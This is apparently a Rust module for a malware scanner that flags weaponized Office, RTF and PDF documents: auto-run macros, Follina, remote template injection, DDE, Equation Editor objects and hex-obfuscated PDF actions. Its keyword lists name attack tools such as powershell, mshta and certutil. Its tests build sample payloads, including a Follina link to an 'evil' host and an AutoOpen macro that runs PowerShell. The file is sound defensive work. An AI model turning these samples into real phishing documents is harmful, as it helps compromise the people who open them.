//! Weaponized document analyzer: OOXML (docx/xlsx/pptx & macro variants), legacy OLE2 Office,
//! RTF and PDF. Detects the delivery tricks used by phishing payloads — auto-executing VBA,
//! Excel 4.0 macro sheets, remote template injection, Follina (ms-msdt), DDE, Equation Editor
//! exploits, PDF auto-actions / JavaScript / launch actions and obfuscated PDF names.

use std::io::{Cursor, Read};

const MAX_OOXML_ENTRIES: usize = 512;
const MAX_OOXML_PART_BYTES: u64 = 8 * 1024 * 1024;

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum DocumentKind {
    Ooxml,
    Ole2,
    Rtf,
    Pdf,
}

impl DocumentKind {
    pub fn sniff(data: &[u8]) -> Option<Self> {
        if data.starts_with(b"\xD0\xCF\x11\xE0\xA1\xB1\x1A\xE1") {
            Some(Self::Ole2)
        } else if data.starts_with(b"{\\rt") {
            Some(Self::Rtf)
        } else if data[..data.len().min(1024)].windows(5).any(|w| w == b"%PDF-") {
            Some(Self::Pdf)
        } else if data.starts_with(b"PK\x03\x04") && contains(&data[..data.len().min(64 * 1024)], b"[Content_Types].xml") {
            Some(Self::Ooxml)
        } else {
            None
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub enum DocSeverity {
    Low,
    Medium,
    High,
    Critical,
}

#[derive(Debug, Clone)]
pub struct DocFinding {
    pub rule_id: &'static str,
    pub title: &'static str,
    pub detail: String,
    pub severity: DocSeverity,
    pub weight: u32,
    pub mitre: &'static str,
}

pub fn analyze_document(data: &[u8]) -> (Option<DocumentKind>, Vec<DocFinding>) {
    let Some(kind) = DocumentKind::sniff(data) else {
        return (None, Vec::new());
    };
    let findings = match kind {
        DocumentKind::Ooxml => analyze_ooxml(data),
        DocumentKind::Ole2 => analyze_ole2(data),
        DocumentKind::Rtf => analyze_rtf(data),
        DocumentKind::Pdf => analyze_pdf(data),
    };
    (Some(kind), findings)
}

fn contains(hay: &[u8], needle: &[u8]) -> bool {
    !needle.is_empty() && hay.windows(needle.len()).any(|w| w == needle)
}

fn contains_ci(hay_lower: &str, needles: &[&str]) -> Vec<String> {
    needles.iter().filter(|n| hay_lower.contains(**n)).map(|s| s.to_string()).collect()
}

const VBA_AUTOEXEC: &[&str] = &[
    "autoopen", "auto_open", "document_open", "workbook_open", "autoexec", "autoclose", "document_close",
    "auto_close", "workbook_activate", "document_contentcontrolonenter", "frame1_layout", "inkpicture1_painted",
];

const VBA_SUSPICIOUS: &[&str] = &[
    "shell", "wscript.shell", "createobject", "powershell", "urldownloadtofile", "msxml2.xmlhttp",
    "adodb.stream", "savetofile", "callbyname", "environ(", "virtualalloc", "rtlmovememory",
    "createthread", "lib \"kernel32", "winhttp", "certutil", "mshta", "regsvr32", "rundll32",
    "getobject(\"winmgmts", "chr(", "strreverse",
];

fn macro_findings(code_lower: &str, out: &mut Vec<DocFinding>, source: &str) {
    let auto = contains_ci(code_lower, VBA_AUTOEXEC);
    let susp = contains_ci(code_lower, VBA_SUSPICIOUS);
    let shellcode = susp.iter().any(|s| s == "virtualalloc" || s == "rtlmovememory" || s == "createthread");
    if shellcode {
        out.push(DocFinding {
            rule_id: "GHOST-DOC-MACRO-SHELLCODE",
            title: "VBA Macro Shellcode Loader",
            detail: format!("{} declares Win32 memory APIs ({}) to run shellcode from a macro.", source, susp.join(", ")),
            severity: DocSeverity::Critical,
            weight: 90,
            mitre: "T1059.005 - Visual Basic",
        });
    }
    if !auto.is_empty() && !susp.is_empty() {
        out.push(DocFinding {
            rule_id: "GHOST-DOC-MACRO-AUTOEXEC",
            title: "Auto-Executing Malicious VBA Macro",
            detail: format!("{} auto-runs via [{}] and uses [{}].", source, auto.join(", "), susp.join(", ")),
            severity: DocSeverity::High,
            weight: 70,
            mitre: "T1204.002 - Malicious File (Macro)",
        });
    } else if !auto.is_empty() || susp.len() >= 2 {
        out.push(DocFinding {
            rule_id: "GHOST-DOC-MACRO",
            title: "Document Contains VBA Macros",
            detail: format!(
                "{} contains VBA code (auto-exec: [{}], capabilities: [{}]).",
                source,
                auto.join(", "),
                susp.join(", ")
            ),
            severity: DocSeverity::Medium,
            weight: 30,
            mitre: "T1137 - Office Application Startup",
        });
    }
}

fn analyze_ooxml(data: &[u8]) -> Vec<DocFinding> {
    let mut out = Vec::new();
    let Ok(mut archive) = zip::ZipArchive::new(Cursor::new(data)) else {
        return out;
    };
    let mut saw_vba = false;
    let mut vba_text = String::new();
    let mut external_templates: Vec<String> = Vec::new();
    let mut follina: Vec<String> = Vec::new();
    let mut external_ole: Vec<String> = Vec::new();
    let mut dde = false;
    let mut xlm_sheets = 0usize;
    let mut activex = 0usize;
    let mut embedded_exec: Vec<String> = Vec::new();

    for idx in 0..archive.len().min(MAX_OOXML_ENTRIES) {
        let Ok(entry) = archive.by_index(idx) else { continue };
        let name = entry.name().to_ascii_lowercase();
        let size = entry.size();

        if name.contains("macrosheets/") {
            xlm_sheets += 1;
        }
        if name.contains("activex/") && name.ends_with(".xml") {
            activex += 1;
        }
        let interesting = name.ends_with("vbaproject.bin")
            || name.ends_with(".rels")
            || name.ends_with("document.xml")
            || name.contains("embeddings/")
            || (name.contains("macrosheets/") && name.ends_with(".xml"));
        if !interesting || size > MAX_OOXML_PART_BYTES {
            continue;
        }
        let mut buf = Vec::with_capacity(size as usize);
        if entry.take(MAX_OOXML_PART_BYTES).read_to_end(&mut buf).is_err() {
            continue;
        }
        let lower = String::from_utf8_lossy(&buf).to_ascii_lowercase();

        if name.ends_with("vbaproject.bin") {
            saw_vba = true;
            vba_text.push_str(&lower);
        } else if name.ends_with(".rels") {
            for rel in lower.split("<relationship").skip(1) {
                if !rel.contains("targetmode=\"external\"") {
                    continue;
                }
                let target = attr(rel, "target").unwrap_or_default();
                if target.starts_with("mhtml:") || target.contains("ms-msdt:") || target.contains("!x-usc:") || target.contains("search-ms:") {
                    follina.push(target);
                } else if rel.contains("/attachedtemplate\"") || rel.contains("/frame\"") || rel.contains("/subdocument\"") {
                    external_templates.push(target);
                } else if rel.contains("/oleobject\"") {
                    external_ole.push(target);
                }
            }
        } else if name.ends_with("document.xml") {
            if lower.contains("ddeauto") || lower.contains(">dde ") || lower.contains("\"dde ") {
                dde = true;
            }
        } else if name.contains("embeddings/") {
            for ext in [".exe", ".scr", ".bat", ".cmd", ".ps1", ".vbs", ".js", ".hta", ".lnk", ".dll"] {
                if lower.contains(ext) && (buf.starts_with(b"\xD0\xCF\x11\xE0") || contains(&buf, b"This program cannot be run")) {
                    embedded_exec.push(format!("{} ({})", name, ext));
                    break;
                }
            }
        } else if name.contains("macrosheets/") {
            vba_text.push_str(&lower);
        }
    }

    if !follina.is_empty() {
        out.push(DocFinding {
            rule_id: "GHOST-DOC-FOLLINA",
            title: "Follina MSDT/MHTML Remote Code Execution (CVE-2022-30190)",
            detail: format!("External relationship targets protocol handler: {}", follina.join(", ")),
            severity: DocSeverity::Critical,
            weight: 95,
            mitre: "T1203 - Exploitation for Client Execution",
        });
    }
    if !external_templates.is_empty() {
        out.push(DocFinding {
            rule_id: "GHOST-DOC-TEMPLATE-INJECTION",
            title: "Remote Template Injection",
            detail: format!("Document loads an external template/frame: {}", external_templates.join(", ")),
            severity: DocSeverity::High,
            weight: 75,
            mitre: "T1221 - Template Injection",
        });
    }
    if !external_ole.is_empty() {
        out.push(DocFinding {
            rule_id: "GHOST-DOC-EXTERNAL-OLE",
            title: "Externally Linked OLE Object",
            detail: format!("OLE object fetched from: {}", external_ole.join(", ")),
            severity: DocSeverity::High,
            weight: 60,
            mitre: "T1203 - Exploitation for Client Execution",
        });
    }
    if dde {
        out.push(DocFinding {
            rule_id: "GHOST-DOC-DDE",
            title: "DDE Auto-Execution Field",
            detail: "Word field code uses DDE/DDEAUTO to launch commands.".into(),
            severity: DocSeverity::High,
            weight: 70,
            mitre: "T1559.002 - Dynamic Data Exchange",
        });
    }
    if xlm_sheets > 0 {
        let exec = vba_text.contains("exec(") || vba_text.contains("call(") || vba_text.contains("register(");
        out.push(DocFinding {
            rule_id: "GHOST-DOC-XLM-MACRO",
            title: "Excel 4.0 (XLM) Macro Sheet",
            detail: format!(
                "{} XLM macro sheet(s){}.",
                xlm_sheets,
                if exec { " invoking EXEC/CALL/REGISTER" } else { "" }
            ),
            severity: if exec { DocSeverity::High } else { DocSeverity::Medium },
            weight: if exec { 75 } else { 40 },
            mitre: "T1059 - Command and Scripting Interpreter",
        });
    }
    if saw_vba {
        macro_findings(&vba_text, &mut out, "vbaProject.bin");
        if !out.iter().any(|f| f.rule_id.starts_with("GHOST-DOC-MACRO")) {
            out.push(DocFinding {
                rule_id: "GHOST-DOC-MACRO",
                title: "Document Contains VBA Macros",
                detail: "Macro-enabled document (vbaProject.bin present).".into(),
                severity: DocSeverity::Low,
                weight: 10,
                mitre: "T1137 - Office Application Startup",
            });
        }
    }
    if !embedded_exec.is_empty() {
        out.push(DocFinding {
            rule_id: "GHOST-DOC-EMBEDDED-EXEC",
            title: "Executable/Script Packaged Inside Document",
            detail: format!("Embedded OLE package carries: {}", embedded_exec.join(", ")),
            severity: DocSeverity::High,
            weight: 65,
            mitre: "T1027.009 - Embedded Payloads",
        });
    }
    if activex >= 10 {
        out.push(DocFinding {
            rule_id: "GHOST-DOC-ACTIVEX-SPRAY",
            title: "Excessive ActiveX Controls (Heap Spray Pattern)",
            detail: format!("{} ActiveX control parts embedded.", activex),
            severity: DocSeverity::High,
            weight: 60,
            mitre: "T1203 - Exploitation for Client Execution",
        });
    }
    out
}

fn attr(fragment: &str, name: &str) -> Option<String> {
    let key = format!("{}=\"", name);
    let start = fragment.find(&key)? + key.len();
    let end = fragment[start..].find('"')? + start;
    Some(fragment[start..end].to_string())
}

fn analyze_ole2(data: &[u8]) -> Vec<DocFinding> {
    let mut out = Vec::new();
    // VBA streams are compressed, but stream names, `Attribute VB_` headers and most identifiers
    // survive the LZ77 copy tokens well enough for keyword heuristics.
    let text = String::from_utf8_lossy(&data[..data.len().min(32 * 1024 * 1024)]).to_ascii_lowercase();
    let has_vba = text.contains("_vba_project") || text.contains("attribute vb_") || contains(data, b"V\0B\0A\0");
    if has_vba {
        macro_findings(&text, &mut out, "OLE2 VBA project");
    }
    let has_equation = text.contains("equation.3") || contains(data, b"\x02\xCE\x02\x00\x00\x00\x00\x00\xC0\x00\x00\x00\x00\x00\x00\x46");
    if has_equation {
        out.push(DocFinding {
            rule_id: "GHOST-DOC-EQUATION-EDITOR",
            title: "Equation Editor OLE Object (CVE-2017-11882 / CVE-2018-0802)",
            detail: "Document embeds a Microsoft Equation 3.0 object, a common memory-corruption exploit vector.".into(),
            severity: DocSeverity::Critical,
            weight: 85,
            mitre: "T1203 - Exploitation for Client Execution",
        });
    }
    if (text.contains("excel 4.0") || contains(data, b"\x85\x00\x0E\x00")) && text.contains("auto_open") {
        out.push(DocFinding {
            rule_id: "GHOST-DOC-XLM-MACRO",
            title: "Excel 4.0 (XLM) Macro Sheet",
            detail: "Legacy workbook with auto-open XLM macro sheet.".into(),
            severity: DocSeverity::High,
            weight: 70,
            mitre: "T1059 - Command and Scripting Interpreter",
        });
    }
    out
}

fn analyze_rtf(data: &[u8]) -> Vec<DocFinding> {
    let mut out = Vec::new();
    let text = String::from_utf8_lossy(&data[..data.len().min(32 * 1024 * 1024)]).to_ascii_lowercase();
    // RTF embeds OLE objects as hex; strip whitespace inside \objdata to catch split hex.
    let compact: String = text.chars().filter(|c| !c.is_ascii_whitespace()).collect();
    let has_obj = compact.contains("\\objdata");
    let auto_update = compact.contains("\\objupdate") || compact.contains("\\objautlink");
    // "Equation.3" and its CLSID in hex form.
    let equation = compact.contains("4571756174696f6e2e33") || compact.contains("0002ce02") || compact.contains("02ce020000000000c000000000000046");
    let ole_package = compact.contains("5061636b616765"); // "Package"
    if equation {
        out.push(DocFinding {
            rule_id: "GHOST-DOC-EQUATION-EDITOR",
            title: "RTF Equation Editor Exploit (CVE-2017-11882 / CVE-2018-0802)",
            detail: "RTF embeds an Equation.3 OLE object in hex form.".into(),
            severity: DocSeverity::Critical,
            weight: 90,
            mitre: "T1203 - Exploitation for Client Execution",
        });
    }
    if has_obj && auto_update {
        out.push(DocFinding {
            rule_id: "GHOST-DOC-RTF-AUTO-OBJECT",
            title: "RTF Auto-Updating Embedded Object",
            detail: "\\objdata with \\objupdate/\\objautlink forces OLE object activation on open.".into(),
            severity: DocSeverity::High,
            weight: 65,
            mitre: "T1203 - Exploitation for Client Execution",
        });
    } else if has_obj && ole_package {
        out.push(DocFinding {
            rule_id: "GHOST-DOC-RTF-PACKAGE",
            title: "RTF Embedded OLE Package",
            detail: "RTF carries an OLE Packager object (dropped file on activation).".into(),
            severity: DocSeverity::Medium,
            weight: 40,
            mitre: "T1027.009 - Embedded Payloads",
        });
    }
    if !data.starts_with(b"{\\rtf1") && data.starts_with(b"{\\rt") {
        out.push(DocFinding {
            rule_id: "GHOST-DOC-RTF-MALFORMED-HEADER",
            title: "Malformed RTF Header (Parser Evasion)",
            detail: "RTF header deviates from {\\rtf1 — a known trick to bypass format detectors.".into(),
            severity: DocSeverity::Medium,
            weight: 30,
            mitre: "T1027 - Obfuscated Files or Information",
        });
    }
    out
}

/// PDF names that trigger code or file actions; hex-escaping one of these is a strong evasion signal.
const PDF_SENSITIVE_NAMES: &[&str] = &[
    "/JavaScript", "/JS", "/OpenAction", "/AA", "/Launch", "/EmbeddedFile", "/EmbeddedFiles", "/RichMedia", "/XFA", "/URI", "/SubmitForm",
];

/// Decodes PDF name hex escapes (`/J#61vaScript` → `/JavaScript`).
/// Returns the decoded text and every *sensitive* name that had been hex-escaped.
fn normalize_pdf_names(raw: &[u8]) -> (String, Vec<String>) {
    let mut out = Vec::with_capacity(raw.len());
    let mut escaped_sensitive = Vec::new();
    let mut i = 0usize;
    let mut name_start: Option<usize> = None;
    let mut name_escaped = false;
    let finish = |out: &Vec<u8>, start: Option<usize>, escaped: bool, acc: &mut Vec<String>| {
        if let (Some(s), true) = (start, escaped) {
            let name = String::from_utf8_lossy(&out[s..]).into_owned();
            if PDF_SENSITIVE_NAMES.contains(&name.as_str()) && !acc.contains(&name) {
                acc.push(name);
            }
        }
    };
    while i < raw.len() {
        let b = raw[i];
        let ends_name = b == b'/' || b.is_ascii_whitespace() || b"()<>[]{}%".contains(&b);
        if name_start.is_some() && ends_name {
            finish(&out, name_start, name_escaped, &mut escaped_sensitive);
            name_start = None;
        }
        if b == b'/' {
            name_start = Some(out.len());
            name_escaped = false;
        }
        if name_start.is_some() && b == b'#' && i + 2 < raw.len() {
            if let Ok(v) = u8::from_str_radix(std::str::from_utf8(&raw[i + 1..i + 3]).unwrap_or("zz"), 16) {
                name_escaped = true;
                out.push(v);
                i += 3;
                continue;
            }
        }
        out.push(b);
        i += 1;
    }
    finish(&out, name_start, name_escaped, &mut escaped_sensitive);
    (String::from_utf8_lossy(&out).into_owned(), escaped_sensitive)
}

fn count_name(pdf: &str, name: &str) -> usize {
    // Count `/Name` tokens not followed by another name character (so /JS ≠ /JSX).
    pdf.match_indices(name)
        .filter(|(i, _)| {
            pdf.as_bytes()
                .get(i + name.len())
                .map(|c| !c.is_ascii_alphanumeric())
                .unwrap_or(true)
        })
        .count()
}

fn analyze_pdf(data: &[u8]) -> Vec<DocFinding> {
    let mut out = Vec::new();
    let (pdf, escaped_names) = normalize_pdf_names(&data[..data.len().min(64 * 1024 * 1024)]);
    let js = count_name(&pdf, "/JavaScript") + count_name(&pdf, "/JS");
    // /OpenAction runs on document open; /AA (additional actions) is common on form fields.
    let open_action = count_name(&pdf, "/OpenAction");
    let additional_actions = count_name(&pdf, "/AA");
    let launch = count_name(&pdf, "/Launch");
    let embedded = count_name(&pdf, "/EmbeddedFile") + count_name(&pdf, "/EmbeddedFiles");
    let xfa = count_name(&pdf, "/XFA");
    let richmedia = count_name(&pdf, "/RichMedia");
    let lower = pdf.to_ascii_lowercase();

    if !escaped_names.is_empty() {
        out.push(DocFinding {
            rule_id: "GHOST-PDF-OBFUSCATED-NAMES",
            title: "Obfuscated PDF Action Names (#xx Hex Escapes)",
            detail: format!("Hex-escaped action names hide from scanners: {}", escaped_names.join(", ")),
            severity: DocSeverity::High,
            weight: 50,
            mitre: "T1027 - Obfuscated Files or Information",
        });
    }
    if launch > 0 {
        let cmd = ["cmd.exe", "powershell", "mshta", "/bin/sh", ".exe", ".bat", ".vbs"]
            .iter()
            .filter(|k| lower.contains(**k))
            .map(|s| s.to_string())
            .collect::<Vec<_>>();
        out.push(DocFinding {
            rule_id: "GHOST-PDF-LAUNCH",
            title: "PDF /Launch Action",
            detail: format!("PDF can launch external programs{}.", if cmd.is_empty() { String::new() } else { format!(" ({})", cmd.join(", ")) }),
            severity: if cmd.is_empty() { DocSeverity::Medium } else { DocSeverity::High },
            weight: if cmd.is_empty() { 40 } else { 75 },
            mitre: "T1204.002 - Malicious File",
        });
    }
    if js > 0 {
        let exploit_markers = ["unescape(", "util.printf", "collab.geticon", "media.newplayer", "spell.customdictionaryopen", "getannots", "eval(", "string.fromcharcode"];
        let hits: Vec<String> = exploit_markers.iter().filter(|k| lower.contains(**k)).map(|s| s.to_string()).collect();
        let auto = open_action + additional_actions;
        let (severity, weight, title) = if auto > 0 && !hits.is_empty() {
            (DocSeverity::Critical, 85, "Auto-Executing Obfuscated PDF JavaScript")
        } else if !hits.is_empty() {
            (DocSeverity::High, 55, "PDF JavaScript With Exploit Primitives")
        } else if open_action > 0 {
            (DocSeverity::Medium, 30, "Auto-Executing PDF JavaScript")
        } else {
            (DocSeverity::Low, 10, "PDF Contains JavaScript")
        };
        out.push(DocFinding {
            rule_id: "GHOST-PDF-JAVASCRIPT",
            title,
            detail: format!(
                "{} JavaScript object(s), {} auto-action(s){}.",
                js,
                open_action + additional_actions,
                if hits.is_empty() { String::new() } else { format!(", exploit markers: {}", hits.join(", ")) }
            ),
            severity,
            weight,
            mitre: "T1059.007 - JavaScript",
        });
    }
    if embedded > 0 && (open_action > 0 || js > 0) {
        out.push(DocFinding {
            rule_id: "GHOST-PDF-EMBEDDED-AUTOOPEN",
            title: "PDF Embedded File With Auto-Action",
            detail: format!("{} embedded file(s) combined with JavaScript/auto-actions (dropper pattern).", embedded),
            severity: DocSeverity::High,
            weight: 60,
            mitre: "T1027.009 - Embedded Payloads",
        });
    }
    if (xfa > 0 || richmedia > 0) && js > 0 {
        out.push(DocFinding {
            rule_id: "GHOST-PDF-XFA-RICHMEDIA",
            title: "PDF XFA/RichMedia With Script",
            detail: "Scripted XFA forms or Flash RichMedia — historical exploit surface.".into(),
            severity: DocSeverity::Medium,
            weight: 35,
            mitre: "T1203 - Exploitation for Client Execution",
        });
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::io::Write;

    fn ooxml(parts: &[(&str, &str)]) -> Vec<u8> {
        let mut w = zip::ZipWriter::new(Cursor::new(Vec::new()));
        let opts: zip::write::SimpleFileOptions = Default::default();
        w.start_file("[Content_Types].xml", opts).unwrap();
        w.write_all(b"<Types/>").unwrap();
        for (n, c) in parts {
            w.start_file(*n, opts).unwrap();
            w.write_all(c.as_bytes()).unwrap();
        }
        w.finish().unwrap().into_inner()
    }

    fn ids(f: &[DocFinding]) -> Vec<&'static str> {
        f.iter().map(|x| x.rule_id).collect()
    }

    #[test]
    fn follina_and_template_injection() {
        let doc = ooxml(&[(
            "word/_rels/document.xml.rels",
            r#"<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/oleObject" Target="mhtml:http://evil/x.html!x-usc:http://evil/x.html" TargetMode="External"/><Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://evil/t.dotm" TargetMode="External"/></Relationships>"#,
        )]);
        let (kind, f) = analyze_document(&doc);
        assert_eq!(kind, Some(DocumentKind::Ooxml));
        assert!(ids(&f).contains(&"GHOST-DOC-FOLLINA"));
        assert!(ids(&f).contains(&"GHOST-DOC-TEMPLATE-INJECTION"));
    }

    #[test]
    fn vba_autoexec_macro() {
        let doc = ooxml(&[("word/vbaProject.bin", "Attribute VB_Name\nSub AutoOpen()\n Shell \"powershell -c x\"\nEnd Sub")]);
        let (_, f) = analyze_document(&doc);
        assert!(ids(&f).contains(&"GHOST-DOC-MACRO-AUTOEXEC"), "{:?}", ids(&f));
    }

    #[test]
    fn benign_docx_is_clean() {
        let doc = ooxml(&[
            ("word/document.xml", "<w:document><w:body><w:p>Hello quarterly report</w:p></w:body></w:document>"),
            ("word/_rels/document.xml.rels", r#"<Relationships><Relationship Id="rId1" Type="http://x/hyperlink" Target="https://example.com" TargetMode="External"/></Relationships>"#),
        ]);
        let (_, f) = analyze_document(&doc);
        assert!(f.is_empty(), "{:?}", ids(&f));
    }

    #[test]
    fn pdf_obfuscated_openaction_javascript() {
        let pdf = b"%PDF-1.7\n1 0 obj << /Type /Catalog /Open#41ction 2 0 R >> endobj\n2 0 obj << /S /J#61va#53cript /J#53 (var s = unescape('%u9090'); eval(s);) >> endobj\n%%EOF";
        let (kind, f) = analyze_document(pdf);
        assert_eq!(kind, Some(DocumentKind::Pdf));
        assert!(ids(&f).contains(&"GHOST-PDF-OBFUSCATED-NAMES"));
        let js = f.iter().find(|x| x.rule_id == "GHOST-PDF-JAVASCRIPT").expect("js finding");
        assert_eq!(js.severity, DocSeverity::Critical);
    }

    #[test]
    fn pdf_form_actions_and_benign_escapes_stay_low() {
        // Interactive form: field-level /AA + JavaScript, and a harmless #20 escape in a font name.
        let pdf = b"%PDF-1.6\n1 0 obj << /FT /Tx /AA << /K << /S /JavaScript /JS (AFNumber_Keystroke(2);) >> >> /DA (/Arial#20Bold 9 Tf) >> endobj\n%%EOF";
        let (_, f) = analyze_document(pdf);
        assert!(!ids(&f).contains(&"GHOST-PDF-OBFUSCATED-NAMES"), "{:?}", ids(&f));
        assert!(f.iter().all(|x| x.severity <= DocSeverity::Medium), "{:?}", ids(&f));
    }

    #[test]
    fn rtf_equation_editor() {
        let rtf = b"{\\rtf1{\\object\\objemb\\objupdate{\\*\\objclass Equation.3}{\\*\\objdata 0105000002000000 0b000000 4571756174696f6e2e3300}}}";
        let (_, f) = analyze_document(rtf);
        assert!(ids(&f).contains(&"GHOST-DOC-EQUATION-EDITOR"));
        assert!(ids(&f).contains(&"GHOST-DOC-RTF-AUTO-OBJECT"));
    }
}
